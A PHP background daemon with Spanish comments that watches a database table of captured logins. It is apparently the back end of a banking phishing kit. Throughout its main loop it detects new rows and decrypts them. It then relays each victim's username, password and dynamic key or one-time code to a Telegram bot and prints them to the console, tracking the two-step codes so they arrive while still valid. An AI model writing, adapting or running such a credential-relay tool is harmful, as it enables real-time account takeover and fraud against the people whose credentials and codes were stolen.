<?php
/**
 * Monitor de Base de Datos en Segundo Plano (Daemon / Servicio)
 * Ejecuta este script para vigilar la base de datos sin necesidad de tener el navegador abierto.
 * Comando: c:\xampp\php\php.exe daemon.php
 */

require_once __DIR__ . '/api.php';

echo "=========================================================\n";
echo "   SISTEMA DE ALERTA DE SONIDO Y PUSH - BASE DE DATOS    \n";
echo "=========================================================\n";
echo "Iniciando vigilancia continua con auto-desencriptación...\n";

$cfg = getConfig();
echo "Host BD: " . $cfg['db']['host'] . ":" . $cfg['db']['port'] . "\n";
echo "Base de datos: " . $cfg['db']['database'] . "\n";
echo "Tabla vigilada: " . $cfg['db']['table'] . " (Columna: " . $cfg['db']['id_column'] . ")\n";
echo "Intervalo de sondeo: " . $cfg['monitor']['interval_seconds'] . " segundos\n";
echo "Telegram habilitado: " . ($cfg['telegram']['enabled'] ? 'SI' : 'NO') . "\n";
echo "Desencriptación AES-256: " . (!empty($cfg['security']['auto_decrypt']) ? 'ACTIVA (Credenciales limpias)' : 'DESACTIVADA') . "\n";
echo "---------------------------------------------------------\n";
echo "Presiona Ctrl + C en cualquier momento para detener.\n\n";

$consecutiveErrors = 0;

while (true) {
    try {
        $cfg = getConfig();
        $db = $cfg['db'];
        $table = $db['table'];
        $idCol = $db['id_column'];
        $lastSeenId = (int)($cfg['monitor']['last_seen_id'] ?? 0);
        $lastSeenTime = $cfg['monitor']['last_seen_time'] ?? '';
        $notifiedOtps = $cfg['monitor']['notified_otps'] ?? [];
        if (!is_array($notifiedOtps)) $notifiedOtps = [];
        $interval = max(1, (int)($cfg['monitor']['interval_seconds'] ?? 1));

        $pdo = getDbConnection();

        // Detectar columnas de la tabla para soporte de clave dinámica, fecha y contraseñas
        $colsStmt = $pdo->query("SHOW COLUMNS FROM `{$table}`");
        $cols = $colsStmt->fetchAll(PDO::FETCH_COLUMN);

        // Detectar columna de OTP / Clave dinámica
        $otpCol = null;
        foreach (['clave_dinamica', 'clave2', 'otp', 'dinamica', 'token'] as $cand) {
            if (in_array($cand, $cols)) {
                $otpCol = $cand;
                break;
            }
        }

        // Detectar columna de fecha
        $dateCol = null;
        foreach (['fecha_registro', 'created_at', 'updated_at', 'fecha', 'registro'] as $cand) {
            if (in_array($cand, $cols)) {
                $dateCol = $cand;
                break;
            }
        }

        // Obtener el ID máximo actual en la tabla
        $maxStmt = $pdo->query("SELECT COALESCE(MAX(`{$idCol}`), 0) as max_id FROM `{$table}`");
        $currentMaxId = (int)$maxStmt->fetch()['max_id'];

        if ($lastSeenId <= 0) {
            $lastSeenId = $currentMaxId;
            $cfg['monitor']['last_seen_id'] = $currentMaxId;

            if ($dateCol) {
                $timeStmt = $pdo->query("SELECT COALESCE(MAX(`{$dateCol}`), NOW()) as max_time FROM `{$table}`");
                $cfg['monitor']['last_seen_time'] = (string)$timeStmt->fetch()['max_time'];
            }

            if ($otpCol) {
                $existingOtpStmt = $pdo->query("SELECT `{$idCol}`, `{$otpCol}` FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != ''");
                while ($eR = $existingOtpStmt->fetch()) {
                    $eKey = $eR[$idCol] . ':' . trim((string)$eR[$otpCol]);
                    if (!in_array($eKey, $notifiedOtps)) {
                        $notifiedOtps[] = $eKey;
                    }
                }
                $cfg['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);
            }

            saveConfig($cfg);
            echo "[" . date('H:i:s') . "] Puntero inicializado al ID: {$currentMaxId}. Esperando nuevos registros...\n";
            sleep($interval);
            continue;
        }

        // AUTO-RECUPERACIÓN: Si la tabla fue vaciada o reiniciada
        if ($currentMaxId < $lastSeenId) {
            $lastSeenId = $currentMaxId;
            $cfg['monitor']['last_seen_id'] = $currentMaxId;
            saveConfig($cfg);
            echo "[" . date('H:i:s') . "] 🔄 Detectado reinicio/vaciado de tabla. Puntero auto-sincronizado al ID #{$currentMaxId}.\n";
        }

        // 1. Buscar nuevos registros (Paso 1: usuario y clave1)
        $newRecords = [];
        $highestId = $lastSeenId;
        $newSeenTime = $lastSeenTime;

        $stmt = $pdo->prepare("SELECT * FROM `{$table}` WHERE `{$idCol}` > ? ORDER BY `{$idCol}` ASC LIMIT 50");
        $stmt->execute([$lastSeenId]);
        $rows = $stmt->fetchAll();

        foreach ($rows as $r) {
            $rId = (int)($r[$idCol] ?? 0);
            if ($rId > $highestId) $highestId = $rId;
            $decrypted = desencriptarFila($r);
            $newRecords[] = $decrypted;

            if ($dateCol && !empty($r[$dateCol])) {
                if (empty($newSeenTime) || $r[$dateCol] > $newSeenTime) {
                    $newSeenTime = $r[$dateCol];
                }
            }

            if ($otpCol && !empty($r[$otpCol])) {
                $k = $rId . ':' . trim((string)$r[$otpCol]);
                if (!in_array($k, $notifiedOtps)) {
                    $notifiedOtps[] = $k;
                }
            }
        }

        // Si no hubo nuevo ID, pero hay columna de fecha y un registro existente se actualizó (ej: ON DUPLICATE KEY UPDATE)
        if (empty($newRecords) && $dateCol && !empty($lastSeenTime)) {
            $dupStmt = $pdo->prepare("SELECT * FROM `{$table}` WHERE `{$dateCol}` > ? ORDER BY `{$dateCol}` ASC LIMIT 10");
            $dupStmt->execute([$lastSeenTime]);
            $dupRows = $dupStmt->fetchAll();
            foreach ($dupRows as $row) {
                $decrypted = desencriptarFila($row);
                $newRecords[] = $decrypted;
                if ($row[$dateCol] > $newSeenTime) {
                    $newSeenTime = $row[$dateCol];
                }
                if ($otpCol && !empty($row[$otpCol])) {
                    $otpVal = trim((string)$row[$otpCol]);
                    $otpKey = ($row[$idCol] ?? 0) . ':' . $otpVal;
                    if (!in_array($otpKey, $notifiedOtps)) {
                        $notifiedOtps[] = $otpKey;
                    }
                }
            }
        }

        // 2. Buscar actualizaciones de clave dinámica / clave2 (Paso 2)
        $otpUpdates = [];
        if ($otpCol) {
            $otpQuery = "SELECT * FROM `{$table}` WHERE `{$otpCol}` IS NOT NULL AND `{$otpCol}` != '' ORDER BY `{$idCol}` DESC LIMIT 25";
            $otpStmt = $pdo->query($otpQuery);
            $rawOtpRows = $otpStmt->fetchAll();

            foreach ($rawOtpRows as $otpRow) {
                $otpRowId = $otpRow[$idCol] ?? 0;
                $otpValue = trim((string)($otpRow[$otpCol] ?? ''));
                $otpKey = $otpRowId . ':' . $otpValue;

                if (!empty($otpValue) && !in_array($otpKey, $notifiedOtps)) {
                    $decryptedOtp = desencriptarFila($otpRow);
                    $otpUpdates[] = $decryptedOtp;
                    $notifiedOtps[] = $otpKey;
                }
            }
        }

        // Guardar configuración si hubo cambios
        $cfgChanged = false;
        if ($highestId > $lastSeenId) {
            $cfg['monitor']['last_seen_id'] = $highestId;
            $cfgChanged = true;
        }
        if (!empty($newSeenTime) && $newSeenTime !== $lastSeenTime) {
            $cfg['monitor']['last_seen_time'] = $newSeenTime;
            $cfgChanged = true;
        }
        if (count($notifiedOtps) !== count($cfg['monitor']['notified_otps'] ?? [])) {
            $cfg['monitor']['notified_otps'] = array_slice($notifiedOtps, -300);
            $cfgChanged = true;
        }
        if ($cfgChanged) {
            saveConfig($cfg);
        }

        // 3. Procesar alertas de nuevos registros
        if (count($newRecords) > 0) {
            $newCount = count($newRecords);
            echo "🚨 [" . date('H:i:s') . "] ¡NUEVO REGISTRO DETECTADO! {$newCount} fila(s). Último ID: #{$highestId}\n";

            if (!empty($cfg['telegram']['enabled']) && !empty($cfg['telegram']['bot_token'])) {
                foreach ($newRecords as $idx => $r) {
                    if ($idx < 5) {
                        $text = formatTelegramAlert($r, $table, $idCol, false);
                        $sendRes = sendTelegramMessage($text);
                        $userStr = $r['usuario'] ?? ($r['cliente'] ?? 'N/A');
                        $passStr = $r['clave'] ?? ($r['clave1'] ?? 'N/A');
                        $otpStr = !empty($r['clave_dinamica']) ? " | Clave Din: {$r['clave_dinamica']}" : (!empty($r['clave2']) ? " | Clave2: {$r['clave2']}" : "");
                        echo "   -> Alerta enviada a Telegram [Usuario: {$userStr} | Clave: {$passStr}{$otpStr}]\n";
                    }
                }
            }
        }

        // 4. Procesar alertas de clave dinámica recibida
        if (count($otpUpdates) > 0) {
            $otpCount = count($otpUpdates);
            echo "⚡ [" . date('H:i:s') . "] ¡CLAVE DINÁMICA DETECTADA! {$otpCount} fila(s) actualizada(s).\n";

            if (!empty($cfg['telegram']['enabled']) && !empty($cfg['telegram']['bot_token'])) {
                foreach ($otpUpdates as $idx => $r) {
                    if ($idx < 5) {
                        $text = formatTelegramAlert($r, $table, $idCol, true);
                        $sendRes = sendTelegramMessage($text);
                        $userStr = $r['usuario'] ?? 'N/A';
                        $otpStr = $r['clave_dinamica'] ?? 'N/A';
                        echo "   -> Clave dinámica enviada a Telegram [Usuario: {$userStr} | Clave Din: {$otpStr}]\n";
                    }
                }
            }
        }

        $consecutiveErrors = 0;
    } catch (Exception $e) {
        $consecutiveErrors++;
        echo "[" . date('H:i:s') . "] Error: " . $e->getMessage() . "\n";
        if ($consecutiveErrors >= 5) {
            echo "Demasiados errores seguidos. Esperando 10 segundos antes de reintentar...\n";
            sleep(10);
            $consecutiveErrors = 0;
            continue;
        }
    }

    sleep($interval);
}
